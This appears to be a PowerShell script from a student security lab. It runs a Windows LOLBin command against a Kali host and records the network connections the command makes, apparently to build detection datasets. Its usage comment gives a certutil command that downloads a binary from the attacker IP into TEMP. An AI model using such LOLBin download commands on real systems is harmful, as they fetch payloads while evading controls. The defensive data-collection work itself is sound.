# run-cmd-sample.ps1 —— 跑一条「系统自带程序」样本并采集（20241422 穆弈涵）
# 用途：执行给定的 Windows 命令（LOLBins / Atomic 类），同时用 collect-netstat.ps1 采集连接。
# 用法：
#   .\run-cmd-sample.ps1 -Name certutil -Run k1 -KaliIp 192.168.72.129 `
#       -Command 'certutil -urlcache -f http://192.168.72.129:8080/x.bin %TEMP%\lol_x.bin'
# 产出：data/raw/lolbins/<Name>/run<Run>/ 下 conn.csv、cmd.log、run.txt

[CmdletBinding()]
param(
    [Parameter(Mandatory = $true)][string]$Name,
    [string]$Run = "k1",
    [Parameter(Mandatory = $true)][string]$KaliIp,
    [Parameter(Mandatory = $true)][string]$Command,
    [int]$PollSec = 2,
    [double]$DurationMin = 2.5
)

$ErrorActionPreference = "Continue"
$root = Split-Path -Parent $PSScriptRoot
$outDir = Join-Path $root "data\raw\lolbins\$Name\run$Run"
New-Item -ItemType Directory -Force -Path $outDir | Out-Null
$csv = Join-Path $outDir "conn.csv"
$cmdLog = Join-Path $outDir "cmd.log"

$collector = Join-Path $PSScriptRoot "collect-netstat.ps1"
$proc = Start-Process -FilePath "powershell.exe" -ArgumentList @(
    "-NoProfile", "-ExecutionPolicy", "Bypass", "-File", $collector,
    "-OutFile", $csv, "-IntervalSec", "$PollSec", "-DurationMin", "$DurationMin", "-Tag", "lolbins-$Name-$Run"
) -PassThru -WindowStyle Hidden

Write-Host ("[{0}/{1}] collector pid={2} -> {3}" -f $Name, $Run, $proc.Id, $csv)
Start-Sleep -Seconds 3   # 预热

$body = $Command.Replace("__KALI__", $KaliIp)
Write-Host ("[{0}/{1}] exec: {2}" -f $Name, $Run, $body)
$start = Get-Date
$out = & cmd.exe /c $body 2>&1
$out | Out-File -FilePath $cmdLog -Encoding UTF8
$elapsed = ((Get-Date) - $start).TotalSeconds

$remain = $DurationMin * 60 - 3 - $elapsed
if ($remain -gt 0) { Start-Sleep -Seconds ([int]$remain) }
if (-not $proc.HasExited) { Stop-Process -Id $proc.Id -Force -ErrorAction SilentlyContinue }

$summary = @(
    "name=$Name", "run=$Run", "kali=$KaliIp", "cmd=$body",
    "elapsed_s=$([math]::Round($elapsed,1))", "student=20241422",
    "outdir=$outDir"
) -join "`n"
[IO.File]::WriteAllText((Join-Path $outDir "run.txt"), $summary, (New-Object System.Text.UTF8Encoding($false)))

Write-Host ("[{0}/{1}] done in {2:N1}s -> {3}" -f $Name, $Run, $elapsed, $outDir)
